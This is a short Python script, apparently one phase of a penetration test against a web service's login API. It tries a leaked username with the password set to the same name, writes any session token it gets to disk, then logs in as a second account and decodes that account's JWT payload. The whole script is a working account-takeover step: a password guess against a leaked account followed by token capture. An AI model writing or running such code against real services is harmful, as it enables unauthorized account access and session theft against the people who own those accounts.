# -*- coding: utf-8 -*-
"""Phase6: one 'account=password' try for leaked name jitaimei, then single login as @xk5520."""
import base64, hashlib, json, ssl, sys, time, urllib.request, urllib.error

sys.path.insert(0, "../phase4")
import bbr_client as c

BASE = c.BASE
UA = c.UA

def login(account, password):
    body = json.dumps({"account": account, "password": password, "deviceInfo": "Safari · iOS"}).encode()
    req = urllib.request.Request(BASE + "/api/auth/login", data=body, method="POST",
                                 headers={"Content-Type": "application/json", "User-Agent": UA,
                                          "Origin": BASE, "Referer": BASE + "/login",
                                          "Accept": "application/json"})
    opener = c._opener("http://127.0.0.1:7897")
    t0 = time.time()
    try:
        with opener.open(req, timeout=30) as r:
            status, hdrs, raw = r.status, dict(r.headers.items()), r.read()
    except urllib.error.HTTPError as e:
        status, hdrs, raw = e.code, dict(e.headers.items()), e.read()
    try:
        j = json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        j = {"_raw": raw[:300].decode("utf-8", "replace")}
    rl = {k: v for k, v in hdrs.items() if k.lower().startswith("ratelimit")}
    return status, j, rl, int((time.time() - t0) * 1000)

out = {"ts_utc": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), "attempts": []}

# 1) leaked username from BBR-02 (jitaimei), account=password, single try
st, j, rl, ms = login("jitaimei", "jitaimei")
rec = {"account": "jitaimei", "password_tried": "<same-as-account>", "status": st,
       "code": j.get("code"), "msg": j.get("msg"), "ratelimit": rl, "ms": ms}
if j.get("code") == 0:
    data = j.get("data") or {}
    rec["ok"] = True
    rec["role"] = data.get("role")
    tok = data.get("token")
    if isinstance(tok, str) and tok.count(".") == 2:
        open("token_jitaimei_p6.txt", "w", encoding="utf-8").write(tok)
        rec["token_sha256_16"] = hashlib.sha256(tok.encode()).hexdigest()[:16]
else:
    rec["ok"] = False
out["attempts"].append(rec)
print(json.dumps(rec, ensure_ascii=False))
time.sleep(1.6)

# 2) controlled login as @xk5520 (1 attempt) for phase6 tests
st, j, rl, ms = login("@xk5520", "@xk5520")
rec = {"account": "@xk5520", "password_tried": "<known>", "status": st,
       "code": j.get("code"), "msg": j.get("msg"), "ratelimit": rl, "ms": ms}
data = j.get("data") or {}
if isinstance(data, dict) and isinstance(data.get("token"), str):
    tok = data["token"]
    open("token_xk5520_p6.txt", "w", encoding="utf-8").write(tok)
    seg = tok.split(".")[1]; seg += "=" * (-len(seg) % 4)
    payload = json.loads(base64.urlsafe_b64decode(seg))
    rec.update({"ok": True, "role": data.get("role"), "expireDays": data.get("expireDays"),
                "token_len": len(tok), "token_sha256_16": hashlib.sha256(tok.encode()).hexdigest()[:16],
                "jwt_payload": payload})
out["attempts"].append(rec)
json.dump(out, open("login_p6.json", "w", encoding="utf-8"), ensure_ascii=False, indent=1)
print(json.dumps(rec, ensure_ascii=False))
